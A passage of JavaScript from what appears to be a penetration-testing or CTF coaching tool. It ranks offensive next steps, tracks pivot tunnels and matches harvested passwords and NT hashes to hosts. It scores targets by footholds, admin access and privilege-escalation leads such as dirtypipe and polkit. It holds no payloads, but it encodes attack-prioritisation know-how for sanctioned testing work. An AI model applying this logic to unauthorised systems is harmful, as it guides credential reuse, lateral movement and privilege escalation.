          || (!hasFoot && !hostDoneForVc && !vcIsNativeToTarget && vcNativeSshKeyPresent && onFlow[insertAt].id === 'ssh-key-login' && (dryMap['ssh-key-login'] || 0) === 0)
          || (!hasFoot && !hostDoneForVc && (dryMap[onFlow[insertAt].id] || 0) === 0
            && (onFlow[insertAt].produces || []).some(function (p) { return /^(?:foothold\.|access\.shell$|web\.source$)/.test(p); })
            && [].concat(onFlow[insertAt].requires_all || [], onFlow[insertAt].requires_any || []).some(function (k) {
              if (!facts.has(k)) return false;
              if (/^vuln\./.test(k)) return true;
              return !vcIsNativeToTarget && (onFlow[insertAt].requires_all || []).indexOf('credential.available') < 0
                && (/^(?:http\.exposed|web\.git_exposed|service\.web_terminal|ftp\.anon_write)$/.test(k) || (k === 'web.exposed_artifact' && facts.has('web.git_exposed')));
            }))
          || ((allowFlagBeforeVc || (!hostDoneForVc && targetAlreadyAuthenticated && onFlow[insertAt].id === 'flag-hunt-root-windows')) && /^flag-hunt-/.test(onFlow[insertAt].id))
          || (hasFoot && !hostDoneForVc && !facts.has('access.root') && !facts.has('access.admin') && !facts.has('access.system') && (dryMap[onFlow[insertAt].id] || 0) === 0 && [].concat(onFlow[insertAt].requires_all || [], onFlow[insertAt].requires_any || []).some(function (k) {
            return facts.has(k) && (/^privesc\.(?!leads$|stored_cred|privileged_group)/.test(k) || /^vuln\.(?:jdwp|screen_suid|dirtypipe|dirtycow|polkit|baron_samedit|chkrootkit)$/.test(k));
          }))
          || ((!hasInitialDump || keepFocusedDumpFirst) && onFlow[insertAt].id === 'dump-secrets' && (dryMap['dump-secrets'] || 0) === 0)
        )) {
          insertAt++;
        }
        onFlow.splice(insertAt, 0, vcAct);
      }
    }
    var shouldDemoteVcForTarget = !!(params && params.target && !doneIds['validate-credential'] && (
      (targetZeroPortScanned && hasUnrecDegTarget) ||
      (!hasFoot && !targetAlreadyAuthenticated && !isUnreachedPivotInOverview && OBOL.context && OBOL.context.pin(eng) === undefined && (!vcResolvedForRank || !vcResolvedForRank.overrideParams) && (function () {
        var allC = (typeof OBOL.context.credentials === 'function') ? OBOL.context.credentials(eng) : [];
        if (!allC.length) return false;
        return !allC.some(function (c) {
          if (!c || !c.user || (!c.password && !c.nthash) || _isSkippedSweepCred(c)) return false;
          return !!_hostCredStatus(eng, params.target, _normBareUser(c.user), c.id, c).needsSweep;
        });
      })())
    ));
    if (shouldDemoteVcForTarget) {
      var demotedVc = onFlow.filter(function (a) { return a && a.id === 'validate-credential'; });
      if (demotedVc.length) {
        onFlow = onFlow.filter(function (a) { return !a || a.id !== 'validate-credential'; });
        demotedVc.forEach(function (a) {
          if (!comingUp.some(function (c) { return c && c.id === a.id; })) comingUp.push(a);
        });
      }
    }
    if (context) {
      function bind(a) {
        var instance = Object.create(a);
        instance.contextTarget = context.target;
        if (a && a.id === 'validate-credential' && vcResolvedForRank && vcResolvedForRank.overrideParams) {
          instance.resolvedContext = Object.assign({}, context, {
            params: Object.assign({}, context.params, vcResolvedForRank.overrideParams),
            overrideParams: vcResolvedForRank.overrideParams
          });
        } else {
          instance.resolvedContext = context;
        }
        return instance;
      }
      onFlow = onFlow.map(bind); comingUp = comingUp.map(bind); reportChecks = reportChecks.map(bind);
    }
    return { eng: eng, facts: facts, params: params, context:context, target: opts.target || null, pack: pack, frontier: frontier,
      onFlow: onFlow, comingUp: comingUp, reportChecks: reportChecks, locked: locked,
      lens: lens, hiddenBy: hiddenBy, factCount: factCount, phaseName: phaseName,
      campId: campId, campTrack: campTrack, hiddenByCamp: hiddenByCamp };
  }
  // The authoritative ranking every screen shares, plus the renderers (prep step + full move card) so the
  // per-target panel can show the exact same "Set Up First" steps and cards the coach does.
  function _extractEstablishedTunnelContext(eng, factsOpt, pivotIpOpt, actionIdOpt) {
    var out = { hasNewlyEstablishedTunnel: false, routedCidrs: [] };
    if (!eng) return out;
    var seenCidr = {};
    function pushCidr(raw) {
      var s = String(raw || '').trim();
      if (/^\d{1,3}(?:\.\d{1,3}){3}\/\d{1,2}$/.test(s) && !seenCidr[s]) {
        seenCidr[s] = 1;
        out.routedCidrs.push(s);
      }
    }
    function pullCidrs(v) {
      if (!v || typeof v !== 'object') return;
      pushCidr(v.subnet); pushCidr(v.cidr); pushCidr(v.route);
      if (Array.isArray(v.subnets)) v.subnets.forEach(pushCidr);
      if (Array.isArray(v.cidrs)) v.cidrs.forEach(pushCidr);
    }
    function isPendingLigolo(pIp, v) {
      var isLig = !!(v && (v.via === 'ligolo' || v.type === 'ligolo' || v.tool === 'ligolo'))
        || actionIdOpt === 'pivot-ligolo' || actionIdOpt === 'ligolo-tunnel-pivot';
      if (!isLig) return false;
      return !!(pIp && OBOL.pack && OBOL.pack.ligoloAwaitingKernelRoute && OBOL.pack.ligoloAwaitingKernelRoute(null, eng, pIp));
    }
    var pivHosts = {};
    if (pivotIpOpt) pivHosts[pivotIpOpt] = 1;
    var checkFacts = Array.isArray(factsOpt) ? factsOpt : [];
    checkFacts.forEach(function (f) {
      if (!f || f.state !== 'supported') return;
      var k = String(f.kind || '');
      if (k !== 'tunnel.route' && k !== 'tunnel.socks' && k !== 'pivot.tunnel.active' && k !== 'pivot.active') return;
      var v = f.value || {};
      var fIp = (f.scope && f.scope.indexOf('host:') === 0) ? f.scope.slice(5) : (v.pivot || v.pivotHost || pivotIpOpt || '');
      if (k === 'pivot.tunnel.active' && v.type && !/^(?:ligolo|chisel|ssh-dynamic|sshuttle)$/i.test(String(v.type))) return;
      if (isPendingLigolo(fIp, v)) return;
      if (fIp) pivHosts[fIp] = 1;
      out.hasNewlyEstablishedTunnel = true;
      pullCidrs(v);
    });
    if (!out.hasNewlyEstablishedTunnel && /^(?:pivot-ligolo|ligolo-tunnel-pivot|pivot-chisel-socks|pivot-sshuttle)$/.test(actionIdOpt || '')
      && pivotIpOpt && _hasEstablishedPivotTunnel(eng, pivotIpOpt)) {
      out.hasNewlyEstablishedTunnel = true;
    }
    (eng.facts || []).forEach(function (f) {
      if (!f || f.state !== 'supported') return;
      var k = String(f.kind || '');
      if (k !== 'tunnel.route' && k !== 'tunnel.socks' && k !== 'pivot.tunnel.active' && k !== 'pivot.active') return;
      var v = f.value || {};
      var fIp = (f.scope && f.scope.indexOf('host:') === 0) ? f.scope.slice(5) : (v.pivot || v.pivotHost || '');
      if (isPendingLigolo(fIp, v)) return;
      if (fIp) pivHosts[fIp] = 1;
      pullCidrs(v);
    });
    var pivHostList = Object.keys(pivHosts);
    if (pivHostList.length) {
      (eng.facts || []).forEach(function (f) {
        if (!f || f.state !== 'supported' || !f.scope || f.scope.indexOf('host:') !== 0) return;
        var fIp = f.scope.slice(5);
        if (!pivHosts[fIp]) return;
        if (!/^(?:host\.multihomed|pivot\.candidate|pivot\.candidate_subnet|network\.subnet_candidate|scan\.local\.routes|scan\.local\.interfaces)$/.test(f.kind || '')) return;
        var tmp = [];
        var fv = f.value || {};
        if (fv.subnet) tmp.push(fv.subnet);
        if (fv.cidr) tmp.push(fv.cidr);
        if (fv.route) tmp.push(fv.route);
        if (Array.isArray(fv.subnets)) tmp = tmp.concat(fv.subnets);
        if (Array.isArray(fv.cidrs)) tmp = tmp.concat(fv.cidrs);
        tmp.forEach(function (c) {
          if (OBOL.pack && OBOL.pack.ipInCidrPrefix && OBOL.pack.ipInCidrPrefix(fIp, c)) return;
          pushCidr(c);
        });
      });
    }
    return out;
  }

  function maybeAutoFocusAfterSweep(opts) {
    opts = opts || {};
    var eng = OBOL.store && OBOL.store.active && OBOL.store.active();
    if (!eng || !Array.isArray(eng.targets) || eng.targets.length < 2) return null;
    var tgts = eng.targets.filter(function (t) { return t && (t.ip || t.id); });
    if (tgts.length < 2) return null;
    var allCreds = (OBOL.context && OBOL.context.credentials) ? OBOL.context.credentials(eng) : [];
    var newlyProvenHosts = {};
    var newlyProvenInteractive = {};

    if (Array.isArray(opts.facts) && opts.facts.length) {
      opts.facts.forEach(function (f) {
        if (!f || f.state !== 'supported' || !/^host:/.test(f.scope || '')) return;
        var hIp = f.scope.slice(5);
        if (!tgts.some(function (t) { return (t.ip || t.id) === hIp; })) return;
        var k = String(f.kind || '');
        var isMssqlSysadminFact = (k === 'mssql.sysadmin') || (k === 'db.admin' && f.value && (!f.value.engine || f.value.engine === 'mssql'));
        var isAdminFact = /^access\.(?:admin|system|root)$|^credential\.admin$/.test(k) || isMssqlSysadminFact || !!(f.value && (f.value.admin === true || /sysadmin/i.test(String(f.value.role || ''))));
        var isInteractiveShellFact = /^(?:(?:winrm|rdp|ssh)\.authenticated|foothold\.(?:windows|linux|webshell)|access\.(?:shell|admin|system|root))$/.test(k) || isMssqlSysadminFact;
        if (isAdminFact || isInteractiveShellFact) newlyProvenInteractive[hIp] = 1;
        if (!(OBOL.context && OBOL.context.pin(eng) === undefined && allCreds.length)) return;
        if (((eng.contextSelections || {}).anonymousByTarget || {})[hIp]) return;
        var isAuthFact = isAdminFact || k === 'credential.validated' || /^(?:smb|ldap|winrm|rdp|ssh|ftp|mssql|wmi)\.authenticated$/.test(k);
        if (!isAuthFact) return;
        var fv = f.value || {};
        var fUser = _normBareUser(fv.user || fv.username || fv.principal || fv.identity || '');
        var fEffNt = (OBOL.facts && OBOL.facts.effectiveNtHash) ? OBOL.facts.effectiveNtHash(fv) : '';
        var hasFactSecretRef = !!(fv.credentialId || fv.credentialFingerprint || fv.secretFingerprint || fv.password || fv.nthash);
        var matched = null, matchedScore = -1;
        for (var ci = 0; ci < allCreds.length; ci++) {
          var cand = allCreds[ci];
          if (!cand) continue;
          var altIds = Array.isArray(cand.altIds) ? cand.altIds : [];
          var altFps = Array.isArray(cand.altFingerprints) ? cand.altFingerprints : [];
          var isMatch = false;
          if (fv.credentialId && (cand.id === fv.credentialId || altIds.indexOf(fv.credentialId) >= 0)) { isMatch = true; }
          else if (fv.credentialFingerprint && (cand.credentialFingerprint === fv.credentialFingerprint || altFps.indexOf(fv.credentialFingerprint) >= 0)) { isMatch = true; }
          else if (fv.secretFingerprint && OBOL.facts && OBOL.facts.fingerprint) {
            var cSecFp = OBOL.facts.fingerprint(cand.nthash ? ('nt:' + String(cand.nthash).toLowerCase()) : ('pw:' + String(cand.password || '')));
            if (cSecFp === fv.secretFingerprint && (!fUser || _normBareUser(cand.user) === fUser)) { isMatch = true; }
          } else if (fUser && _normBareUser(cand.user) === fUser) {
            var cEff = (OBOL.facts && OBOL.facts.effectiveNtHash) ? OBOL.facts.effectiveNtHash(cand) : '';
            if ((fEffNt && cEff && fEffNt === cEff) || (fv.password && cand.password === fv.password) || (fv.nthash && String(cand.nthash || '').toLowerCase() === String(fv.nthash).toLowerCase())) {
              isMatch = true;
            } else if (!hasFactSecretRef) {
              var candSt = _hostCredStatus(eng, hIp, '', cand.id, cand);
              if (candSt.state === 'admin' || candSt.state !== 'failed') isMatch = true;
            }
          }
          if (isMatch) {
            var cScore = (cand.scope === ('host:' + hIp) ? 4 : 0) + (cand.targetBinding ? 2 : 0) + (cand.domain ? 1 : 0) + (cand.password ? 0.5 : 0);
            if (cScore > matchedScore) {
              matched = cand;
              matchedScore = cScore;
            }
          }
        }
        if (matched) {
          var isShellFact = /^(?:(?:winrm|rdp|ssh|mssql)\.authenticated|foothold\.(?:linux|windows))$/.test(k) || isMssqlSysadminFact;
          var curSelId = OBOL.context.selectedId ? OBOL.context.selectedId(eng, hIp) : '';
          var curSelStatus = curSelId ? _hostCredStatus(eng, hIp, '', curSelId) : { state: 'untested' };
          var curSelCred = curSelId ? allCreds.filter(function (c0) { return c0 && c0.id === curSelId; })[0] : null;
          var curSelUser = curSelCred ? _normBareUser(curSelCred.user || '') : '';
          var curHasShellOnHost = !!(curSelUser && Array.isArray(eng.facts) && eng.facts.some(function (ef) {
            if (!ef || ef.state !== 'supported' || ef.scope !== ('host:' + hIp) || !ef.value) return false;
            if (!/^(?:(?:winrm|rdp|ssh|mssql)\.authenticated|foothold\.(?:linux|windows))$/.test(ef.kind || '')) return false;
            var efu = _normBareUser(ef.value.user || ef.value.username || ef.value.principal || ef.value.identity || '');
            return (ef.value.credentialId && ef.value.credentialId === curSelId) || (efu && efu === curSelUser);
          }));
          var sameUserPlainUpgrade = !!(curSelCred && curSelUser && curSelUser === _normBareUser(matched.user || '') && !curSelCred.password && matched.password);
          var shouldUpdateSel = !curSelId
            || sameUserPlainUpgrade
            || (curSelStatus.state !== 'admin' && (isAdminFact || isShellFact || !curHasShellOnHost));
          if (shouldUpdateSel) {
            try { OBOL.context.select(eng, matched.id, hIp); } catch (_e) {}
          }
          newlyProvenHosts[hIp] = isAdminFact ? 2 : Math.max(newlyProvenHosts[hIp] || 0, 1);
        }
      });
    }

    var curActive = (OBOL.store.activeTarget && OBOL.store.activeTarget()) || eng.activeTarget;
    var tunnelCtx = _extractEstablishedTunnelContext(eng, opts.facts, curActive, opts.actionId);
    function isIpInRoutedCidrs(ip, tfOpt) {
      if (!ip) return false;
      if (tunnelCtx.routedCidrs.length && OBOL.pack && OBOL.pack.ipInCidrPrefix) {
        if (tunnelCtx.routedCidrs.some(function (cidr) { return OBOL.pack.ipInCidrPrefix(ip, cidr); })) return true;
      }
      return !!(OBOL.pack && OBOL.pack.isPivotRoutedTarget && OBOL.pack.isPivotRoutedTarget(tfOpt || null, eng, ip));
    }
    if (curActive) {
      var flagsOn = (!OBOL.profile || !OBOL.profile.hasFlags || !eng) ? true : OBOL.profile.hasFlags(eng.profile);
      var curFacts = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(curActive) : null;
      var curComp = evaluateCompletionState(eng, curActive, curFacts, flagsOn);
      if (!curComp || curComp.allTargetsComplete) return null;
      if (!curComp.complete && !Object.keys(newlyProvenHosts).length && !(!flagsOn && tunnelCtx.hasNewlyEstablishedTunnel)) return null;
      var stillHasUntested = allCreds.length > 0 && hasUntestedHostForCred(eng, eng.params || {});
      var unownedTargets = tgts.map(function (t) { return t.ip || t.id; }).filter(function (ip) {
        if (!ip || ip === curActive) return false;
        var tf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
        var tComp = evaluateCompletionState(eng, ip, tf, flagsOn);
        return !tComp || !tComp.complete;
      });
      if (!unownedTargets.length) return null;
      var newlyProvenUnowned = unownedTargets.filter(function (ip) { return !!newlyProvenHosts[ip]; });
      var hasNewInteractiveShellOrAdminOnUnowned = newlyProvenUnowned.some(function (ip) {
        if (newlyProvenHosts[ip] >= 2) return true;
        var tf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
        return !!(tf && (tf.has('winrm.authenticated') || tf.has('ssh.authenticated') || tf.has('rdp.authenticated') || tf.has('foothold.windows') || tf.has('foothold.linux')));
      });
      var curIsDcForDbCheck = !!(curFacts && curFacts.has && (curFacts.has('ad.dc_candidate') || curFacts.has('port:88') || curFacts.has('ad.domain_known')));
      var curNeedsAdGraph = !!(curIsDcForDbCheck && !curFacts.has('ad.graph.collected') && !(eng.activities || []).some(function (a) {
        if (!a) return false;
        var aid = a.action_id || a.actionId || '';
        return aid === 'bloodhound-collect' && !(a.outcome && (a.outcome.kind === 'environment-error' || a.outcome.kind === 'parser-error'));
      }));
      var hasNewDbActionableOnUnowned = !curNeedsAdGraph && !_hasConfirmedAclLead(curFacts) && newlyProvenUnowned.some(function (ip) {
        var tf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
        return _hasActionableUnprobedMssql(eng, ip, tf);
      });
      var hasNewShellOrAdminOnUnowned = hasNewInteractiveShellOrAdminOnUnowned || hasNewDbActionableOnUnowned;

      if (!curComp.complete) {
        var curHasFootholdOrAdmin = !!(curFacts && (
          curFacts.has('access.admin') || curFacts.has('access.system') || curFacts.has('access.root')
          || curFacts.has('foothold.windows') || curFacts.has('foothold.linux') || curFacts.has('access.shell')
        ));
        var curHasRootFlag = !!(curFacts && (curFacts.has('objective.root_flag') || curFacts.has('host.system_flag_sweep_complete') || curFacts.has('host.root_flag_sweep_complete')));
        var canPivotToProven = ((!curHasFootholdOrAdmin || curHasRootFlag) && hasNewShellOrAdminOnUnowned)
          || ((!curHasFootholdOrAdmin && !newlyProvenHosts[curActive]) && newlyProvenUnowned.length > 0 && !stillHasUntested)
          || (!flagsOn && tunnelCtx.hasNewlyEstablishedTunnel && unownedTargets.some(function (uip) {
            var utf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(uip) : null;
            return isIpInRoutedCidrs(uip, utf);
          }));
        if (!canPivotToProven) return null;
      }

      function _hostConfirmedAdDomain(tfOpt, tgtOpt) {
        if (!tfOpt || !tfOpt.has) {
          var td0 = String((tgtOpt && tgtOpt.domain) || '').trim().toLowerCase().replace(/\.$/, '');
          return (td0 && td0.indexOf('.') > 0 && td0 !== 'workgroup' && td0 !== 'domain') ? td0 : '';
        }
        if (tfOpt.has('host.workgroup') && !tfOpt.has('ad.domain_known')) return '';
        var vals = [];
        if (tfOpt.values) {
          vals = vals.concat(tfOpt.values('ad.domain_known') || [], tfOpt.values('host.domain') || [], tfOpt.values('ad.dc_candidate') || []);
        }
        for (var vi = 0; vi < vals.length; vi++) {
          var dv = vals[vi] || '';
          var d = String(typeof dv === 'string' ? dv : (dv.domain || dv.name || '')).trim().toLowerCase().replace(/\.$/, '');
          if (d && d.indexOf('.') > 0 && d !== 'workgroup' && d !== 'domain') return d;
        }
        if (tgtOpt && tgtOpt.domain) {
          var td1 = String(tgtOpt.domain).trim().toLowerCase().replace(/\.$/, '');
          if (td1 && td1.indexOf('.') > 0 && td1 !== 'workgroup' && td1 !== 'domain') return td1;
        }
        return '';
      }
      var pivTransitionCur = !!(tunnelCtx.hasNewlyEstablishedTunnel || (curFacts && curFacts.has('host.multihomed') && _hasEstablishedPivotTunnel(eng, curActive)));
      var curTargetObj = tgts.filter(function (t) { return (t.ip || t.id) === curActive; })[0] || null;
      var curAdDomain = _hostConfirmedAdDomain(curFacts, curTargetObj);
      var nextIp = '', nextScore = -1;
      unownedTargets.forEach(function (ip) {
        var scope = 'host:' + ip;
        var openPortsUn = _hostOpenPorts(eng, ip);
        var hasScanUn = _hostHasPortScan(eng, ip, openPortsUn);
        var tfUn = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
        var isNewlyProvenCand = !!(newlyProvenHosts[ip] || newlyProvenInteractive[ip]);
        var isPivRoutedCand = !!(pivTransitionCur && isIpInRoutedCidrs(ip, tfUn));
        var candTargetObj = tgts.filter(function (t) { return (t.ip || t.id) === ip; })[0] || null;
        var candAdDomain = _hostConfirmedAdDomain(tfUn, candTargetObj);
        var isSameActiveAdChain = !!(curAdDomain && candAdDomain && curAdDomain === candAdDomain && !_isUnreachedPivotHost(eng, ip));
        var score = openPortsUn.length + ((newlyProvenHosts[ip] || 0) * 500);
        if (isPivRoutedCand) {
          if (tunnelCtx.hasNewlyEstablishedTunnel) score += 1200;
          if (!hasScanUn || openPortsUn.length === 0) score += 400;
        }
        var tgtIdent = (OBOL.store && OBOL.store.targetIdentity) ? OBOL.store.targetIdentity(ip) : null;
        var tgtAliases = ((tgtIdent && tgtIdent.aliases) || []).map(function (a) { return String(a || '').toLowerCase(); });
        var hasMatchingForHostCred = allCreds.some(function (c) {
          if (!c || !c.forHost || (!c.password && !c.nthash) || _isSkippedSweepCred(c)) return false;
          var fh = String(c.forHost).toLowerCase().split('.')[0];
          if (!fh || (tgtAliases.indexOf(fh) < 0 && tgtAliases.indexOf(String(c.forHost).toLowerCase()) < 0)) return false;
          var st = _hostCredStatus(eng, ip, _normBareUser(c.user), c.id, c);
          return st.state === 'untested' || st.needsSweep;
        });
        if (hasMatchingForHostCred) score += 350;
        var maxAuthTier = 0, hasDcHint = false;
        ((eng.facts) || []).forEach(function (f) {
          if (!f || f.state !== 'supported' || f.scope !== scope) return;
          var k = String(f.kind || '');
          var fv = f.value || {};
          if (/^access\.(?:admin|system|root)$/.test(k) || k === 'mssql.sysadmin' || (k === 'db.admin' && (!fv.engine || fv.engine === 'mssql')) || fv.admin === true) { if (maxAuthTier < 1000) maxAuthTier = 1000; }
          else if (/^foothold\.|^access\.shell$/.test(k)) { if (maxAuthTier < 800) maxAuthTier = 800; }
          else if (/^(?:winrm|ssh|rdp)\.authenticated$/.test(k)) { if (maxAuthTier < 600) maxAuthTier = 600; }
          else if (k === 'credential.validated' || (/^(?:smb|ldap|mssql)\.authenticated$/.test(k) && (fv.user || fv.username || fv.principal))) {
            if (maxAuthTier < 400) maxAuthTier = 400;
          } else if (k === 'ad.dc_candidate' || k === 'port:88') {
            hasDcHint = true;
          }
        });
        if (maxAuthTier < 550 && _hasActionableUnprobedMssql(eng, ip, tfUn)) maxAuthTier = 550;
        var isReachableDcTarget = !!(hasDcHint || String((candTargetObj && candTargetObj.role) || '').toLowerCase() === 'dc') && !_isUnreachedPivotHost(eng, ip);
        var engHasAdDomainEvidence = !!(curAdDomain || candAdDomain || allCreds.some(function (c) { return c && c.domain && c.domain.indexOf('.') > 0; }) || (eng.facts || []).some(function (f) { return f && f.state === 'supported' && /^(?:ad\.|kerberos\.)/.test(f.kind || ''); }));
        if (curComp.complete && !isNewlyProvenCand && !isPivRoutedCand && !isSameActiveAdChain && !(isReachableDcTarget && engHasAdDomainEvidence) && maxAuthTier < 600 && !hasMatchingForHostCred) {
          return;
        }
        score += maxAuthTier + (hasDcHint ? 100 : 0) + (isReachableDcTarget && engHasAdDomainEvidence ? 450 : 0);
        if (score > nextScore) {
          nextScore = score;
          nextIp = ip;
        }
      });
      if (!nextIp) {
        if (curComp.complete) {
          _autoFocusSwitchNotice = null;
          OBOL.store.update(function (e) {
            if (e && e.ui) delete e.ui.lastAutoFocusSwitch;
          }, 'ui');
          if (OBOL.store.setActiveTarget) OBOL.store.setActiveTarget(null);
          if (!opts.quiet && U && U.toast) {
            U.toast('Host ' + curActive + ' complete - showing All Targets');
          }
        }
        return null;
      }
      var fromTgtObj1 = tgts.filter(function (t) { return (t.ip || t.id) === curActive; })[0];
      var toTgtObj1 = tgts.filter(function (t) { return (t.ip || t.id) === nextIp; })[0];
      var fromHost1 = (fromTgtObj1 && fromTgtObj1.hostname) || ((OBOL.store.targetIdentity && OBOL.store.targetIdentity(curActive)) || {}).hostname || '';
      var toHost1 = (toTgtObj1 && toTgtObj1.hostname) || ((OBOL.store.targetIdentity && OBOL.store.targetIdentity(nextIp)) || {}).hostname || '';
      var swNotice1 = {
        fromIp: curActive,
        fromHost: fromHost1,
        toIp: nextIp,
        toHost: toHost1,
        reason: curComp.complete ? 'host-complete' : 'cred-sweep',
        at: Date.now()
      };
      _autoFocusSwitchNotice = swNotice1;
      OBOL.store.update(function (e) {
        e.ui = e.ui || {};
        e.ui.lastAutoFocusSwitch = swNotice1;
      }, 'ui');
      if (OBOL.store.setActiveTarget) OBOL.store.setActiveTarget(nextIp);
      if (!opts.quiet && U && U.toast) {
        U.toast((curComp.complete ? ('Host ' + curActive + ' complete') : 'Credential sweep hit') + ' - focusing Cockpit on ' + nextIp);
      }
      return nextIp;
    }

    var flagsOnSweep = (!OBOL.profile || !OBOL.profile.hasFlags || !eng) ? true : OBOL.profile.hasFlags(eng.profile);
    var newlyProvenUnownedInteractive = tgts.map(function (t) { return t.ip || t.id; }).filter(function (ip) {
      if (!ip || !newlyProvenInteractive[ip]) return false;
      var tf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
      var tComp = evaluateCompletionState(eng, ip, tf, flagsOnSweep);
      return !tComp || !tComp.complete;
    });
    var hasUnownedRoutedTarget = tunnelCtx.hasNewlyEstablishedTunnel && tgts.some(function (t) {
      var ip = t && (t.ip || t.id);
      if (!ip) return false;
      var tf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
      var tComp = evaluateCompletionState(eng, ip, tf, flagsOnSweep);
      return (!tComp || !tComp.complete) && isIpInRoutedCidrs(ip, tf);
    });
    var reachableTgts = tgts.filter(function (t) {
      var ip = t && (t.ip || t.id);
      return ip && !_isUnreachedPivotHost(eng, ip);
    });
    if (!newlyProvenUnownedInteractive.length && !hasUnownedRoutedTarget) {
      if (eng.ui && eng.ui.autoFocusedAfterSweep) return null;

      var anyHostAuthenticated = ((eng.facts) || []).some(function (f) {
        return f && f.state === 'supported' && /^(?:access\.(?:admin|system|root)|foothold\.|credential\.validated|(?:smb|ldap|winrm|rdp|ssh|mssql)\.authenticated)$/.test(f.kind || '');
      });
      var degRecoveredOnTarget = function (ip) {
        return ((eng.facts) || []).some(function (f) {
          return f && f.state === 'supported' && f.scope === ('host:' + ip)
            && f.kind === 'scan.nmap.degraded' && f.value && f.value.quickRecovered === true;
        });
      };
      var newlyScannedHostsInPaste = {};
      if (Array.isArray(opts.facts)) {
        opts.facts.forEach(function (f) {
          if (!f || f.state !== 'supported' || !/^host:/.test(f.scope || '')) return;
          if (/^(?:ports\.open|scan\.nmap\.(?:quick|version|full))$/.test(f.kind || '')) {
            newlyScannedHostsInPaste[f.scope.slice(5)] = 1;
          }
        });
      }
      var newlyScannedIpList = Object.keys(newlyScannedHostsInPaste);
      var allScanned = reachableTgts.length > 0 && reachableTgts.every(function (t) {
        var ip = t.ip || t.id;
        var scope = 'host:' + ip;
        var openPorts = _hostOpenPorts(eng, ip);
        var hasPorts = _hostHasPortScan(eng, ip, openPorts);
        if (anyHostAuthenticated || (hasPorts && openPorts.length === 0) || (hasPorts && openPorts.length > 0 && degRecoveredOnTarget(ip))) return hasPorts;
        var hasVer = ((eng.facts) || []).some(function (f) {
          return f && f.state === 'supported' && f.scope === scope
            && (f.kind === 'scan.nmap.version' || f.kind === 'scan.nmap.full');
        });
        return hasPorts && hasVer;
      });
      if (!allScanned) return null;

      if (allCreds.length > 0 && hasUntestedHostForCred(eng, eng.params || {})) {
        var untestedReachableWithCred = reachableTgts.filter(function (t) {
          var rIp = t.ip || t.id;
          return allCreds.some(function (c) {
            if (!c || !c.user || (!c.password && !c.nthash) || _isSkippedSweepCred(c)) return false;
            return _hostCredStatus(eng, rIp, _normBareUser(c.user), c.id, c).needsSweep;
          });
        });
        var singleOriginEntryReady = untestedReachableWithCred.length === 1 && (function () {
          var onlyIp = untestedReachableWithCred[0].ip || untestedReachableWithCred[0].id;
          if (_hostOpenPorts(eng, onlyIp).length === 0) return false;
          var isRecoveryOrSingleFollowup = degRecoveredOnTarget(onlyIp) || (reachableTgts.length > 1 && newlyScannedIpList.length === 1 && newlyScannedIpList[0] === onlyIp);
          if (!isRecoveryOrSingleFollowup) return false;
          return allCreds.some(function (c) {
            if (!c || !c.user || (!c.password && !c.nthash) || _isSkippedSweepCred(c)) return false;
            var isOrig = c.originHost === onlyIp || c.scope === ('host:' + onlyIp) || _credMatchesForHost(eng, onlyIp, c);
            return isOrig && _hostCredStatus(eng, onlyIp, _normBareUser(c.user), c.id, c).needsSweep;
          });
        })();
        if (!singleOriginEntryReady) return null;
      }
    }

    var anyZeroPortTarget = tgts.length > 1 && tgts.some(function (t) {
      var oIp = t && (t.ip || t.id);
      return oIp && _hostOpenPorts(eng, oIp).length === 0;
    });
    var bestIp = '', bestScore = -1;
    tgts.forEach(function (t) {
      var ip = t.ip || t.id;
      var tf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
      var needsPivotSetup = !!(anyZeroPortTarget && tf && tf.has && tf.has('host.multihomed') && !_hasEstablishedPivotTunnel(eng, ip));
      var tComp = evaluateCompletionState(eng, ip, tf, flagsOnSweep);
      var targetOwnedAndDone = !needsPivotSetup && !!(tComp && tComp.complete);
      if (targetOwnedAndDone) return;
      var scope = 'host:' + ip;
      var openPortsBest = _hostOpenPorts(eng, ip);
      var hasScanBest = _hostHasPortScan(eng, ip, openPortsBest);
      var score = openPortsBest.length + (newlyProvenInteractive[ip] ? 2000 : 0) + ((newlyProvenHosts[ip] || 0) * 500);
      if (openPortsBest.length > 0 && allCreds.some(function (c) {
        if (!c || !c.user || (!c.password && !c.nthash) || _isSkippedSweepCred(c)) return false;
        var isOriginOrBound = c.originHost === ip || c.scope === ('host:' + ip) || _credMatchesForHost(eng, ip, c);
        if (!isOriginOrBound) return false;
        return _hostCredStatus(eng, ip, _normBareUser(c.user), c.id, c).needsSweep;
      })) {
        score += 350;
      }
      if (openPortsBest.length > 0 && tf && Array.isArray(tf.facts) && tf.facts.some(function (vf) {
        return vf && vf.state === 'supported' && /^vuln\./.test(vf.kind || '');
      })) {
        score += 200;
      }
      if (tunnelCtx.hasNewlyEstablishedTunnel && isIpInRoutedCidrs(ip, tf)) {
        score += 1200;
        if (!hasScanBest || openPortsBest.length === 0) score += 400;
      }
      ((eng.facts) || []).forEach(function (f) {
        if (!f || f.state !== 'supported' || f.scope !== scope) return;
        var k = String(f.kind || '');
        if (/^access\.(?:admin|system|root)$/.test(k)) score += 1000;
        else if (/^foothold\.|^access\.shell$/.test(k)) score += 800;
        else if (/^(?:winrm|ssh|rdp)\.authenticated$/.test(k)) score += 600;
        else if (k === 'credential.validated' || /^(?:smb|ldap|mssql)\.authenticated$/.test(k)) score += 400;
        else if (k === 'ad.dc_candidate' || k === 'port:88') score += 100;
      });
      if (_hasActionableUnprobedMssql(eng, ip, tf)) score += 550;
      if (score > bestScore) {
        bestScore = score;
        bestIp = ip;
      }
    });
    if (!bestIp) return null;
    var swFromIp2 = (OBOL.store.activeTarget && OBOL.store.activeTarget()) || eng.activeTarget || '';
    if (swFromIp2 && swFromIp2 !== bestIp) {
      var fromTgtObj2 = tgts.filter(function (t) { return (t.ip || t.id) === swFromIp2; })[0];
      var toTgtObj2 = tgts.filter(function (t) { return (t.ip || t.id) === bestIp; })[0];
